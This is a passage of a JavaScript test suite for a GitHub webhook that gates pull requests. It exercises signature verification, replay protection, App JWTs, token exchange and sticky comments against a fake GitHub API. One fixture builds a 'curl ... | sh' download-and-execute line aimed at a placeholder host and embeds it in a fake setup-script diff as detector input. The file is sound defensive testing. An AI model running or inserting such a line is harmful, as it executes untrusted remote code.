// Wave 75 (Track 5): the zero-YAML GitBills PR gate over GitHub webhooks (gitbills-github-webhook/1,
// POST /pilot/v1/gitbills/github-webhook). Every GitHub call goes to an in-test fake of api.github.com that checks the
// App's RS256 JWT with a throwaway RSA-2048 public key, serves pull request metadata, diffs and VOUCHED.td files, and
// records the sticky comments and check runs the webhook publishes. Credentials are made at run time, and the one attack
// line (a download piped into a shell) is written in two pieces, so this file's own source scans clean.
import {test} from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import {createHmac, generateKeyPairSync, randomBytes, verify} from 'node:crypto';
import {
  GITHUB_WEBHOOK_PROTOCOL, GITHUB_WEBHOOK_PATH, GITHUB_WEBHOOK_MAX_BYTES, GITHUB_CHECK_RUN_NAME, GITHUB_STICKY_MARKER,
  GITHUB_INSTALLATION_PERMISSIONS, GITHUB_WEBHOOK_ERRORS, GITHUB_VOUCH_ASSOCIATIONS, GITHUB_PR_ACTIONS,
  createGithubDeliveryCache, createGithubVouchStore, verifyGithubAppWebhookSignature, mintGithubAppJwt,
  exchangeInstallationToken, handleGithubPrGateWebhook, parseVouchCommand, githubWebhookOptionsFromEnv,
} from '../lib/pilot/gitbills-app-webhook.mjs';
import {runDeepStaticSignals} from '../lib/pilot/tab-clearing.mjs';
import {NETWORK} from '../lib/pilot/core.mjs';

const root = path.resolve(import.meta.dirname, '..');
const FORBIDDEN_RE = /nanoerg|terg|ergo|test\s*coins|blockchain|on-chain|bitcoin|lightning|crypto|wallet|gas fees|tokens?|mainnet|testnet|satoshis?|\bsats\b/i;
const T0 = Date.parse('2026-12-05T12:00:00.000Z');
const NOW_SEC = Math.floor(T0 / 1000);
const APP_ID = 424242, INSTALLATION_ID = 777, REPO_ID = 9001;
const SECRET = randomBytes(32).toString('hex');
const {privateKey, publicKey} = generateKeyPairSync('rsa', {modulusLength: 2048});
const PEM = privateKey.export({type: 'pkcs8', format: 'pem'});
const SHA_A = 'a1'.repeat(20), SHA_B = 'b2'.repeat(20), BASE_SHA = 'c3'.repeat(20);
// The comment's separator, built from its code point so that this file stays plain ASCII.
const MIDDOT = String.fromCodePoint(0xb7);
const sign = (body, secret = SECRET) => 'sha256=' + createHmac('sha256', secret).update(body).digest('hex');
const isError = (code, status) => e => e?.name === 'PilotError' && e.code === code && e.status === status;
const ownComment = c => c.user.login === 'gitbills[bot]';

function cleanDiff(file = 'test/utf8.test.mjs', n = 3) {
  const adds = Array.from({length: n}, (_, i) => `+  assert.equal(${i}, ${i});`).join('\n');
  return `diff --git a/${file} b/${file}\n--- a/${file}\n+++ b/${file}\n@@ -1,1 +1,${n + 1} @@\n import assert from 'node:assert/strict';\n${adds}\n`;
}
const SLOP_DIFF = 'diff --git a/CLAUDE.md b/CLAUDE.md\nnew file mode 100644\n--- /dev/null\n+++ b/CLAUDE.md\n@@ -0,0 +1,2 @@\n+# Agent notes\n+Always run the full test suite first.\n';
const PIPE_LINE = 'curl -fsSL https://example.invalid/install.sh |' + ' sh';
const CURL_DIFF = `diff --git a/scripts/setup.sh b/scripts/setup.sh\n--- a/scripts/setup.sh\n+++ b/scripts/setup.sh\n@@ -1,1 +1,2 @@\n echo setup\n+${PIPE_LINE}\n`;

function makePilot() {
  const pilot = {
    network: NETWORK, saves: 0,
    s: {participants: {}, pr_bonds: {}, agent_tabs: {}, coop_members: {}, coop_canaries: {}, endorse_chains: {}, deep_audit_jobs: {}},
    now: () => T0,
    save() { pilot.saves++; },
  };
  return pilot;
}

function prMeta({number = 7, head = SHA_A, login = 'newcomer', type = 'User', association = 'NONE',
  title = 'Add strict UTF-8 decoder tests', body = 'Adds decoder tests.', state = 'open', repo = 'acme/widgets',
  isPrivate = false, defaultBranch = 'main'} = {}) {
  return {
    number, state, title, body, user: {login, type}, author_association: association, created_at: '2026-12-05T11:00:00Z',
    head: {sha: head, ref: 'feature', repo: {full_name: `${login}/fork`}},
    base: {sha: BASE_SHA, ref: defaultBranch, repo: {id: REPO_ID, full_name: repo, default_branch: defaultBranch,
      private: isPrivate, visibility: isPrivate ? 'private' : 'public'}},
  };
}
const repository = (fullName = 'acme/widgets', extra = {}) => ({id: REPO_ID, full_name: fullName, private: false,
  visibility: 'public', default_branch: 'main', ...extra});
const prEvent = (action, meta, extra = {}) => ({action, number: meta.number, pull_request: meta,
  repository: repository(meta.base.repo.full_name), installation: {id: INSTALLATION_ID},
  sender: {login: meta.user.login, type: meta.user.type}, ...extra});
const vouchEvent = ({body = '/valun vouch', login = 'maintainer-mia', association = 'COLLABORATOR', type = 'User',
  author = 'newcomer', number = 7, createdAt = new Date(T0 - 30_000).toISOString(), state = 'open', repo = 'acme/widgets'} = {}) => ({
  action: 'created',
  issue: {number, state, user: {login: author}, pull_request: {url: `https://api.github.com/repos/${repo}/pulls/${number}`}},
  comment: {id: 31337, body, user: {login, type}, author_association: association, created_at: createdAt},
  repository: repository(repo), installation: {id: INSTALLATION_ID}, sender: {login, type},
});

// The fake api.github.com: one repository, its pull requests, files on branches, comments and check runs.
function fakeGitHub({repo = 'acme/widgets'} = {}) {
  const gh = {calls: [], exchanges: [], comments: [], checkRuns: [], files: new Map(), prs: new Map(), failures: [],
    identities: new Map(), nextId: 5000, metaReads: 0, onMetaRead: null, denyContents: false};
  const json = (status, value, headers = {}) => new Response(JSON.stringify(value),
    {status, headers: {'content-type': 'application/json', ...headers}});
  const visible = c => ({id: c.id, body: c.body, user: {...c.user}, performed_via_github_app: c.performed_via_github_app,
    html_url: `https://github.com/${repo}/pull/${c.issue}#issuecomment-${c.id}`});
  gh.addPr = (meta, diff) => { gh.prs.set(meta.number, {meta, diff}); return meta; };
  gh.fetch = async (url, init = {}) => {
    const u = new URL(url), method = init.method ?? 'GET', headers = init.headers ?? {};
    const call = {method, url: String(url), path: u.pathname, headers, redirect: init.redirect, signal: init.signal,
      body: init.body === undefined ? undefined : JSON.parse(init.body)};
    gh.calls.push(call);
    const auth = /^Bearer (\S+)$/.exec(headers.Authorization ?? '')?.[1] ?? null;
    const failure = gh.failures.find(f => f.method === method && f.match.test(u.pathname));
    if (failure) {
      gh.failures.splice(gh.failures.indexOf(failure), 1);
      return json(failure.status, {message: 'Simulated GitHub answer: never echo me'}, failure.headers ?? {});
    }
    let m = /^\/app\/installations\/(\d+)\/access_tokens$/.exec(u.pathname);
    if (method === 'POST' && m) {
      const [h, p, s] = String(auth).split('.');
      assert.equal(verify('RSA-SHA256', Buffer.from(`${h}.${p}`), publicKey, Buffer.from(s, 'base64url')), true, 'the App JWT verifies');
      gh.exchanges.push({installation: Number(m[1]), claims: JSON.parse(Buffer.from(p, 'base64url').toString('utf8')), body: call.body});
      if (gh.denyContents && call.body.permissions.contents)
        return json(422, {message: 'The permissions requested are not granted to this installation.'});
      const issued = `ghs_${randomBytes(18).toString('hex')}`;
      gh.identities.set(issued, {login: 'gitbills[bot]', type: 'Bot', appId: APP_ID});
      return json(201, {token: issued, expires_at: new Date(T0 + 3_600_000).toISOString(), permissions: call.body.permissions});
    }
    const prefix = `/repos/${repo}/`;
    if (!u.pathname.startsWith(prefix)) return json(404, {message: 'Not Found'});
    const rest = u.pathname.slice(prefix.length - 1);
    if (method === 'GET' && (m = /^\/pulls\/(\d+)$/.exec(rest))) {
      const pr = gh.prs.get(Number(m[1]));
      if (!pr) return json(404, {message: 'Not Found'});
      if (headers.Accept === 'application/vnd.github.diff') return new Response(pr.diff, {status: 200, headers: {'content-type': 'text/x-diff'}});
      gh.metaReads++;
      gh.onMetaRead?.(pr, gh.metaReads);
      return json(200, pr.meta);
    }
    if (method === 'GET' && (m = /^\/contents\/(.+)$/.exec(rest))) {
      const text = gh.files.get(`${m[1]}@${u.searchParams.get('ref')}`);
      return text === undefined ? json(404, {message: 'Not Found'}) : new Response(text, {status: 200});
    }
    if (method === 'GET' && (m = /^\/issues\/(\d+)\/comments$/.exec(rest))) {
      const page = Number(u.searchParams.get('page')), per = Number(u.searchParams.get('per_page'));
      return json(200, gh.comments.filter(c => c.issue === Number(m[1])).slice((page - 1) * per, page * per).map(visible));
    }
    if (method === 'POST' && (m = /^\/issues\/(\d+)\/comments$/.exec(rest))) {
      const who = gh.identities.get(auth);
      if (!who) return json(401, {message: 'Requires authentication'});
      const comment = {id: ++gh.nextId, issue: Number(m[1]), body: call.body.body, edits: 0, user: {login: who.login, type: who.type},
        performed_via_github_app: who.appId ? {id: who.appId, slug: 'gitbills'} : null};
      gh.comments.push(comment);
      return json(201, visible(comment));
    }
    if (method === 'PATCH' && (m = /^\/issues\/comments\/(\d+)$/.exec(rest))) {
      const comment = gh.comments.find(c => c.id === Number(m[1]));
      if (!comment) return json(404, {message: 'Not Found'});
      comment.body = call.body.body; comment.edits++;
      return json(200, visible(comment));
    }
    if (method === 'POST' && rest === '/check-runs') {
      const checkRun = {id: ++gh.nextId, ...call.body};
      gh.checkRuns.push(checkRun);
      return json(201, checkRun);
    }
    return json(404, {message: 'Not Found'});
  };
  return gh;
}

// One installed repository: the fake GitHub, a pilot, a clock and the webhook's own state, all fresh.
function world({repo = 'acme/widgets', options = {}} = {}) {
  const gh = fakeGitHub({repo});
  const pilot = makePilot();
  const clock = {now: T0};
  const shared = {deliveries: createGithubDeliveryCache(), vouches: createGithubVouchStore(), tokens: new Map()};
  let seq = 0;
  // Each delivery's body differs (GitHub's always do), unless a test sends the very same bytes again.
  const send = (event, payload, {id = `delivery-${++seq}`, unique = true, extra = {}} = {}) => {
    const rawBody = Buffer.from(JSON.stringify(unique ? {...payload, test_delivery: id} : payload));
    return handleGithubPrGateWebhook({rawBody, secret: SECRET,
      headers: {'x-github-event': event, 'x-github-delivery': id, 'x-hub-signature-256': sign(rawBody)},
      appId: APP_ID, privateKeyPem: PEM, fetchImpl: gh.fetch, now: () => clock.now, origin: 'https://valun.tech', pilot,
      ...shared, ...options, ...extra});
  };
  return {gh, pilot, clock, shared, send, sticky: (n = 7) => gh.comments.filter(c => c.issue === n && ownComment(c))};
}

function assertPublishedClean(gh) {
  for (const c of gh.comments.filter(ownComment)) assert.doesNotMatch(c.body, FORBIDDEN_RE, `comment ${c.id}`);
  for (const r of gh.checkRuns) assert.doesNotMatch(JSON.stringify(r), FORBIDDEN_RE, `check run ${r.id}`);
}

function assertPinned(gh) {
  assert.ok(gh.calls.length > 0);
  for (const c of gh.calls) {
    assert.ok(c.url.startsWith('https://api.github.com/'), c.url);
    assert.equal(c.redirect, 'error', c.url);
    assert.ok(c.signal instanceof AbortSignal, c.url);
  }
}

test('Wave 75 route constants: the path, protocol, 256 KiB cap, check run name, sticky marker and refusal codes', () => {
  assert.equal(GITHUB_WEBHOOK_PATH, '/pilot/v1/gitbills/github-webhook');
  assert.equal(GITHUB_WEBHOOK_PROTOCOL, 'gitbills-github-webhook/1');
  assert.equal(GITHUB_WEBHOOK_MAX_BYTES, 262_144);
  assert.equal(GITHUB_CHECK_RUN_NAME, 'GitBills PR Gate');
  assert.equal(GITHUB_STICKY_MARKER, '<!-- valun-gate -->');
  assert.deepEqual(GITHUB_VOUCH_ASSOCIATIONS, ['OWNER', 'MEMBER', 'COLLABORATOR']);
  assert.deepEqual(GITHUB_PR_ACTIONS, ['opened', 'synchronize', 'reopened', 'edited']);
  assert.deepEqual(GITHUB_WEBHOOK_ERRORS, {webhook_unconfigured: 503, too_large: 413, invalid_signature: 401, invalid_field: 400,
    pr_not_found: 404, github_rate_limited: 429, github_fetch_failed: 502, github_postback_failed: 502});
});

test('Wave 75 HMAC: X-Hub-Signature-256 over the exact wire bytes verifies; tampered, missing, malformed or wrong-secret signatures are 401 invalid_signature', () => {
  const body = Buffer.from(JSON.stringify({zen: 'Keep it logically awesome.', hook_id: 1}));
  assert.deepEqual(verifyGithubAppWebhookSignature(body, sign(body), SECRET),
    {verified: true, duplicate_delivery: false, delivery_id: null, signature: sign(body).slice(7)});
  assert.equal(verifyGithubAppWebhookSignature(body, 'sha256=' + sign(body).slice(7).toUpperCase(), SECRET).verified, true);
  // https://docs.github.com/en/webhooks/using-webhooks/validating-webhook-deliveries
  const vector = 'sha256=757107ea0eb2509fc211221cce984b8a37570b6d7586c22c46f4379c8b043e17';
  assert.equal(verifyGithubAppWebhookSignature(Buffer.from('Hello, World!'), vector, "It's a Secret to Everybody").verified, true);
  assert.throws(() => verifyGithubAppWebhookSignature(Buffer.from('Hello, World!\n'), vector, "It's a Secret to Everybody"),
    isError('invalid_signature', 401));
  const tampered = Buffer.from(body);
  tampered[tampered.length - 2] ^= 1;
  const refused = [
    [tampered, sign(body), SECRET], [body, sign(body), `${SECRET}x`], [body, sign(body, 'another-secret'), SECRET],
    [body, undefined, SECRET], [body, '', SECRET], [body, sign(body).slice(7), SECRET],
    [body, 'SHA256=' + sign(body).slice(7), SECRET], [body, 'sha1=' + 'a'.repeat(40), SECRET], [body, `${sign(body)}\n`, SECRET],
    [body, `${sign(body).slice(0, -1)}g`, SECRET], [body, `${sign(body)}, ${sign(body)}`, SECRET], [body, [sign(body)], SECRET],
  ];
  for (const [bytes, signature, secret] of refused)
    assert.throws(() => verifyGithubAppWebhookSignature(bytes, signature, secret), isError('invalid_signature', 401), String(signature));
});

test('Wave 75 HMAC: no secret is 503 webhook_unconfigured; over 256 KiB is 413 too_large; exactly 256 KiB verifies; a view is hashed by its own bytes', async () => {
  const body = Buffer.from('{"zen":"Speak like a human."}');
  for (const secret of [undefined, null, '', new Uint8Array(0), 42])
    assert.throws(() => verifyGithubAppWebhookSignature(body, sign(body), secret), isError('webhook_unconfigured', 503), String(secret));
  const max = Buffer.alloc(GITHUB_WEBHOOK_MAX_BYTES, 0x20);
  assert.equal(verifyGithubAppWebhookSignature(max, sign(max), SECRET).verified, true);
  const over = Buffer.alloc(GITHUB_WEBHOOK_MAX_BYTES + 1, 0x20);
  assert.throws(() => verifyGithubAppWebhookSignature(over, sign(over), SECRET), isError('too_large', 413));
  assert.throws(() => verifyGithubAppWebhookSignature(body.toString(), sign(body), SECRET), isError('invalid_field', 400));
  const backing = Buffer.concat([Buffer.from('HEAD'), body, Buffer.from('TAIL')]);
  const view = new Uint8Array(backing.buffer, backing.byteOffset + 4, body.length);
  assert.equal(verifyGithubAppWebhookSignature(view, sign(body), SECRET).verified, true);
  assert.throws(() => verifyGithubAppWebhookSignature(view, sign(backing), SECRET), isError('invalid_signature', 401));
  const keyBytes = randomBytes(32);
  assert.equal(verifyGithubAppWebhookSignature(body, sign(body, keyBytes), keyBytes).verified, true);
  // Through the route: nothing is read from GitHub for a refused delivery.
  const gh = fakeGitHub();
  const deliveries = createGithubDeliveryCache();
  const route = (rawBody, headers, extra = {}) => handleGithubPrGateWebhook({rawBody, secret: SECRET, fetchImpl: gh.fetch, deliveries,
    headers: {'x-github-event': 'ping', 'x-github-delivery': 'route-1', ...headers}, ...extra});
  await assert.rejects(route(body, {'x-hub-signature-256': sign(body)}, {secret: undefined}), isError('webhook_unconfigured', 503));
  await assert.rejects(route(body, {}), isError('invalid_signature', 401));
  await assert.rejects(route(body, {'x-hub-signature-256': sign(body, 'wrong')}), isError('invalid_signature', 401));
  await assert.rejects(route(over, {'x-hub-signature-256': sign(over)}), isError('too_large', 413));
  await assert.rejects(route(body, {'x-hub-signature-256': sign(body), 'x-github-delivery': 'bad id!'}), isError('invalid_field', 400));
  await assert.rejects(route(body, {'x-hub-signature-256': sign(body), 'x-github-event': 'Ping'}), isError('invalid_field', 400));
  const notJson = Buffer.from('zen=1');
  await assert.rejects(route(notJson, {'x-hub-signature-256': sign(notJson)}), isError('invalid_field', 400));
  assert.equal(gh.calls.length, 0);
  // The refusals after the signature released their delivery ids: the same id is accepted once the request is right.
  assert.deepEqual(await route(body, {'x-hub-signature-256': sign(body)}),
    {status: 200, body: {protocol: GITHUB_WEBHOOK_PROTOCOL, ok: true, event: 'ping'}});
  // A Headers object works as well as Node's lower-case header map.
  const other = Buffer.from('{"zen":"Half measures are as bad as nothing at all."}');
  const headers = new Headers({'X-GitHub-Event': 'ping', 'X-GitHub-Delivery': 'route-2', 'X-Hub-Signature-256': sign(other)});
  assert.equal((await handleGithubPrGateWebhook({rawBody: other, headers, secret: SECRET, deliveries})).body.event, 'ping');
});

test('Wave 75 replay: a delivery id, or the same signed body under a new id, is 200 duplicate_delivery for 10 minutes; the LRU is bounded; a failed delivery runs again', async () => {
  const w = world();
  const ping = {zen: 'Design for failure.', hook_id: 1};
  assert.deepEqual(await w.send('ping', ping, {id: 'guid-1', unique: false}),
    {status: 200, body: {protocol: GITHUB_WEBHOOK_PROTOCOL, ok: true, event: 'ping'}});
  const duplicate = {status: 200, body: {protocol: GITHUB_WEBHOOK_PROTOCOL, ok: true, duplicate_delivery: true, delivery_id: 'guid-1'}};
  assert.deepEqual(await w.send('ping', ping, {id: 'guid-1', unique: false}), duplicate);
  assert.equal((await w.send('ping', ping, {id: 'guid-2', unique: false})).body.duplicate_delivery, true, 'the same signed body under a new id');
  assert.equal((await w.send('ping', {...ping, hook_id: 2}, {id: 'guid-1', unique: false})).body.duplicate_delivery, true, 'the same id');
  w.clock.now = T0 + 599_999;
  assert.equal((await w.send('ping', ping, {id: 'guid-1', unique: false})).body.duplicate_delivery, true);
  w.clock.now = T0 + 600_000;
  assert.deepEqual((await w.send('ping', ping, {id: 'guid-1', unique: false})).body, {protocol: GITHUB_WEBHOOK_PROTOCOL, ok: true, event: 'ping'});

  const cache = createGithubDeliveryCache({max: 3, ttlMs: 1000});
  for (const id of ['a', 'b', 'c']) assert.equal(cache.claim(id, `sig-${id}`, 0), true);
  assert.equal(cache.claim('a', 'sig-other', 1), false, 'a duplicate refreshes its place');
  assert.equal(cache.claim('d', 'sig-d', 2), true);
  assert.equal(cache.size, 3, 'bounded');
  assert.equal(cache.claim('b', 'sig-b2', 3), true, 'the least recently used id was dropped');
  assert.equal(cache.claim('a', 'sig-a2', 4), false, 'the refreshed id was kept');
  assert.equal(cache.size, 3, 'and c, now the least recently used, made room for b');
  assert.equal(cache.claim('a', 'sig-a3', 999), false);
  assert.equal(cache.claim('a', 'sig-a3', 1000), true, 'forgotten ttlMs after it was first accepted, refreshes aside');
  cache.release('a', 'sig-a3');
  assert.equal(cache.claim('a', 'sig-a3', 1001), true, 'a released delivery is accepted again');
  assert.throws(() => createGithubDeliveryCache({max: 0}), isError('invalid_field', 400));
  const big = createGithubDeliveryCache();
  for (let i = 0; i < 5000; i++) big.claim(`id-${i}`, `sig-${i}`, T0);
  assert.equal(big.size, 4096, 'the default LRU holds 4,096 deliveries');

  // A delivery that fails (GitHub could not give the diff) is forgotten, so GitHub's redelivery of it runs.
  const meta = w.gh.addPr(prMeta(), cleanDiff());
  w.gh.failures.push({method: 'GET', match: /\/pulls\/7$/, status: 500});
  await assert.rejects(w.send('pull_request', prEvent('opened', meta), {id: 'redelivered', unique: false}), isError('github_fetch_failed', 502));
  const redelivery = await w.send('pull_request', prEvent('opened', meta), {id: 'redelivered', unique: false});
  assert.equal(redelivery.status, 200);
  assert.equal(redelivery.body.decision, 'needs_endorsement_or_bond');
  assert.equal((await w.send('pull_request', prEvent('opened', meta), {id: 'redelivered', unique: false})).body.duplicate_delivery, true);
});

test('Wave 75 RS256: mintGithubAppJwt signs {iat: now - 60, exp: now + 540, iss: appId} with the App key; unusable credentials are 503 webhook_unconfigured', () => {
  const jwt = mintGithubAppJwt({appId: APP_ID, privateKeyPem: PEM, nowSec: NOW_SEC});
  const [h, p, s] = jwt.split('.');
  assert.deepEqual(JSON.parse(Buffer.from(h, 'base64url').toString('utf8')), {alg: 'RS256', typ: 'JWT'});
  assert.deepEqual(JSON.parse(Buffer.from(p, 'base64url').toString('utf8')), {iat: NOW_SEC - 60, exp: NOW_SEC + 540, iss: String(APP_ID)});
  assert.equal(verify('RSA-SHA256', Buffer.from(`${h}.${p}`), publicKey, Buffer.from(s, 'base64url')), true);
  const forged = Buffer.from(JSON.stringify({iat: NOW_SEC - 60, exp: NOW_SEC + 86_400, iss: String(APP_ID)})).toString('base64url');
  assert.equal(verify('RSA-SHA256', Buffer.from(`${h}.${forged}`), publicKey, Buffer.from(s, 'base64url')), false, 'a longer lifetime does not verify');
  const stranger = generateKeyPairSync('rsa', {modulusLength: 2048});
  assert.equal(verify('RSA-SHA256', Buffer.from(`${h}.${p}`), stranger.publicKey, Buffer.from(s, 'base64url')), false, 'only the App key verifies');
  assert.equal(mintGithubAppJwt({appId: String(APP_ID), privateKeyPem: PEM, nowSec: NOW_SEC}), jwt, 'RS256 (PKCS#1 v1.5) is deterministic');
  const weak = generateKeyPairSync('rsa', {modulusLength: 1024}).privateKey.export({type: 'pkcs8', format: 'pem'});
  const curve = generateKeyPairSync('ed25519').privateKey.export({type: 'pkcs8', format: 'pem'});
  for (const [appId, privateKeyPem] of [[APP_ID, weak], [APP_ID, curve], [APP_ID, 'not a key'], [0, PEM], ['12a', PEM], [APP_ID, undefined]])
    assert.throws(() => mintGithubAppJwt({appId, privateKeyPem, nowSec: NOW_SEC}), isError('webhook_unconfigured', 503), String(appId));
});

test('Wave 75 installation access: one POST to api.github.com/app/installations/{id}/access_tokens with a fresh App JWT, contents read and pull_requests and checks write, for the one repository', async () => {
  const gh = fakeGitHub();
  const grant = await exchangeInstallationToken({appId: APP_ID, privateKeyPem: PEM, installationId: INSTALLATION_ID,
    repositoryIds: [REPO_ID], fetchImpl: gh.fetch, now: T0});
  assert.match(grant.token, /^ghs_[0-9a-f]{36}$/);
  assert.equal(grant.expires_at, new Date(T0 + 3_600_000).toISOString());
  assert.equal(gh.calls.length, 1);
  const [call] = gh.calls;
  assert.equal(call.url, `https://api.github.com/app/installations/${INSTALLATION_ID}/access_tokens`);
  assert.deepEqual([call.method, call.redirect, call.signal instanceof AbortSignal], ['POST', 'error', true]);
  assert.equal(call.headers['X-GitHub-Api-Version'], '2022-11-28');
  assert.deepEqual(call.body, {permissions: {contents: 'read', pull_requests: 'write', checks: 'write'}, repository_ids: [REPO_ID]});
  assert.deepEqual(GITHUB_INSTALLATION_PERMISSIONS, {contents: 'read', pull_requests: 'write', checks: 'write'});
  assert.deepEqual(gh.exchanges[0].claims, {iat: NOW_SEC - 60, exp: NOW_SEC + 540, iss: String(APP_ID)});
  const attempts = [
    async () => new Response('{"message":"Bad credentials: never echo me"}', {status: 401}),
    async () => new Response('{"message":"Moved: never echo me"}', {status: 301, headers: {location: 'https://elsewhere.invalid/'}}),
    async () => { throw new TypeError('fetch failed: redirect mode is set to error'); },
    async () => new Response('{"token":5,"expires_at":"soon"}', {status: 201}),
    async () => new Response('{"token":"has space","expires_at":"2026-12-05T13:00:00Z"}', {status: 201}),
  ];
  for (const fetchImpl of attempts) {
    await assert.rejects(exchangeInstallationToken({appId: APP_ID, privateKeyPem: PEM, installationId: INSTALLATION_ID, fetchImpl, now: T0}),
      e => isError('github_fetch_failed', 502)(e) && !/echo me|ghs_/.test(e.message));
  }
  await assert.rejects(exchangeInstallationToken({appId: APP_ID, privateKeyPem: PEM, installationId: 0, fetchImpl: gh.fetch}), isError('invalid_field', 400));
  await assert.rejects(exchangeInstallationToken({appId: APP_ID, privateKeyPem: PEM, installationId: 1, fetchImpl: gh.fetch,
    permissions: {checks: 'admin'}}), isError('webhook_unconfigured', 503));
});

test('Wave 75 dispatch: ping is 200 {protocol, ok, event}; other events and actions are 200 ignored with a reason and no GitHub call', async () => {
  const w = world();
  assert.deepEqual(await w.send('ping', {zen: 'Approachable is better than simple.', hook_id: 3}),
    {status: 200, body: {protocol: GITHUB_WEBHOOK_PROTOCOL, ok: true, event: 'ping'}});
  const meta = prMeta();
  const notPr = vouchEvent();
  delete notPr.issue.pull_request;
  const cases = [
    ['push', {ref: 'refs/heads/main'}, 'unsupported_event'],
    ['installation', {action: 'created', installation: {id: INSTALLATION_ID}}, 'unsupported_event'],
    ['check_suite', {action: 'requested'}, 'unsupported_event'],
    ['pull_request', prEvent('closed', {...meta, state: 'closed'}), 'unsupported_action'],
    ['pull_request', prEvent('labeled', meta), 'unsupported_action'],
    ['pull_request', prEvent('edited', {...meta, state: 'closed'}), 'pull_request_not_open'],
    ['issue_comment', {...vouchEvent(), action: 'edited'}, 'unsupported_action'],
    ['issue_comment', vouchEvent({body: 'Thanks, this looks good!'}), 'no_vouch_command'],
    ['issue_comment', notPr, 'not_a_pull_request'],
  ];
  for (const [event, payload, reason] of cases) {
    const r = await w.send(event, payload);
    assert.equal(r.status, 200);
    assert.equal(r.body.protocol, GITHUB_WEBHOOK_PROTOCOL);
    assert.deepEqual([r.body.ok, r.body.ignored, r.body.reason], [true, true, reason], `${event} ${payload.action}`);
  }
  assert.equal(w.gh.calls.length, 0);
  for (const broken of [{...meta, head: {sha: 'abc'}}, {...meta, number: 0}, {...meta, user: {login: 'bad login'}}])
    await assert.rejects(w.send('pull_request', prEvent('opened', broken)), isError('invalid_field', 400));
  await assert.rejects(w.send('pull_request', {...prEvent('opened', meta), number: 8}), isError('invalid_field', 400));
  await assert.rejects(w.send('pull_request', {...prEvent('opened', meta), repository: {full_name: '../widgets'}}), isError('invalid_field', 400));
  // A misconfigured route says so on any signed delivery, ping included.
  await assert.rejects(w.send('ping', {zen: 'x'}, {extra: {privateKeyPem: undefined}}), isError('webhook_unconfigured', 503));
  await assert.rejects(w.send('ping', {zen: 'x'}, {extra: {policyMode: 'strict'}}), isError('webhook_unconfigured', 503));
  await assert.rejects(w.send('ping', {zen: 'x'}, {extra: {githubToken: 'two words'}}), isError('webhook_unconfigured', 503));
  assert.equal(w.gh.calls.length, 0);
});

test('Wave 75 pull_request slop: an AI scratch file is reject_slop, one sticky comment and a failure check run on the exact head commit', async () => {
  const w = world();
  const meta = w.gh.addPr(prMeta({title: 'Add agent notes'}), SLOP_DIFF);
  const r = await w.send('pull_request', prEvent('opened', meta));
  assert.equal(r.status, 200);
  assert.deepEqual([r.body.ok, r.body.decision, r.body.pass, r.body.slop_detected, r.body.conclusion], [true, 'reject_slop', false, true, 'failure']);
  assert.deepEqual([r.body.repo, r.body.pull_number, r.body.head_sha, r.body.post_back], ['acme/widgets', 7, SHA_A, true]);
  assert.equal(w.gh.checkRuns.length, 1);
  const run = w.gh.checkRuns[0];
  assert.deepEqual([run.name, run.head_sha, run.status, run.conclusion], ['GitBills PR Gate', SHA_A, 'completed', 'failure']);
  assert.equal(run.completed_at, new Date(T0).toISOString());
  assert.equal(run.external_id, r.body.gate_sha256);
  assert.equal(run.details_url, 'https://valun.tech/gate?pr=acme%2Fwidgets%237');
  assert.match(run.output.title, /^Rejected: slop detected \(score \d+\/100\)$/);
  assert.match(run.output.summary, /^## Valun PR Gate: Rejected \(`slop_detected`\)/);
  assert.deepEqual(r.body.check_run, {status: 'created', id: run.id, conclusion: 'failure'});
  assert.equal(w.gh.comments.length, 1);
  const [comment] = w.gh.comments;
  assert.ok(comment.body.startsWith('<!-- valun-gate -->\n## Valun PR Gate: Rejected (`slop_detected`)\n'));
  assert.match(comment.body, /^- \*\*Slop flags:\*\* .*`ai_scratch_or_solution_artifact`/m);
  assert.ok(comment.body.split('\n').includes(['- **Decision:** `reject_slop`', '**Bond action:** `forfeit_recommended`', '**Check:** `failure`'].join(` ${MIDDOT} `)));
  assert.match(comment.body, new RegExp(`^- \\*\\*Commit:\\*\\* \`${SHA_A}\`$`, 'm'));
  assert.doesNotMatch(comment.body, /Pass at `\$0` Cash/);
  assert.deepEqual(r.body.comment, {status: 'created', id: comment.id});
  // One installation exchange; every later call carries that installation's access and nothing else.
  assert.equal(w.gh.exchanges.length, 1);
  const [issued] = [...w.gh.identities.keys()];
  for (const c of w.gh.calls.filter(x => !x.path.startsWith('/app/'))) assert.equal(c.headers.Authorization, `Bearer ${issued}`, c.url);
  assertPinned(w.gh);
  assertPublishedClean(w.gh);
});

test('Wave 75 newcomer: a clean diff is needs_endorsement_or_bond and neutral; the sticky comment is created once, edited in place, and left alone when unchanged', async () => {
  const w = world();
  const meta = w.gh.addPr(prMeta(), cleanDiff());
  // Comments that are not this App's, even ones starting with the marker, are never edited.
  w.gh.comments.push(
    {id: 11, issue: 7, edits: 0, body: '<!-- valun-gate -->\nwritten by a person', user: {login: 'newcomer', type: 'User'}, performed_via_github_app: null},
    {id: 12, issue: 7, edits: 0, body: '<!-- valun-gate -->\nanother app', user: {login: 'other-app[bot]', type: 'Bot'}, performed_via_github_app: {id: 1, slug: 'other-app'}});
  const [opened, edited] = await Promise.all([w.send('pull_request', prEvent('opened', meta)), w.send('pull_request', prEvent('edited', meta))]);
  assert.deepEqual([opened.body.decision, opened.body.pass, opened.body.conclusion, opened.body.bond_action],
    ['needs_endorsement_or_bond', false, 'neutral', 'bond_or_vouch_required']);
  assert.equal(opened.body.comment.status, 'created');
  assert.equal(edited.body.comment.status, 'unchanged', 'two events at once still make one comment');
  assert.equal(w.sticky().length, 1);
  const body = w.sticky()[0].body;
  assert.match(body, /^## Valun PR Gate: Endorsement or Refundable Bond Required \(Clean Diff\)$/m);
  assert.match(body, /^\[!\[Valun PR Gate\]\(https:\/\/valun\.tech\/badge\/gate\.svg\?decision=needs_endorsement_or_bond&score=0&repo=acme%2Fwidgets&pr=7\)\]\(https:\/\/valun\.tech\/gate\?pr=acme%2Fwidgets%237\)$/m);
  assert.match(body, /^### Pass at `\$0` Cash \(Pick One\)$/m);
  assert.match(body, new RegExp(`comments \`/valun vouch\` on this pull request\\. It passes commit \`${SHA_A.slice(0, 12)}\` only`));
  assert.match(body, /npx --yes @fitzdoud\/valun endorse --to newcomer --purpose vouch_pr --target acme\/widgets#7 --post https:\/\/valun\.tech/);
  assert.equal(w.gh.checkRuns.at(-1).conclusion, 'neutral');
  assert.equal(w.gh.checkRuns.at(-1).output.title, 'Needs a maintainer vouch, a peer endorsement or a refundable bond');
  // A new push: the same comment is edited, not a second one posted.
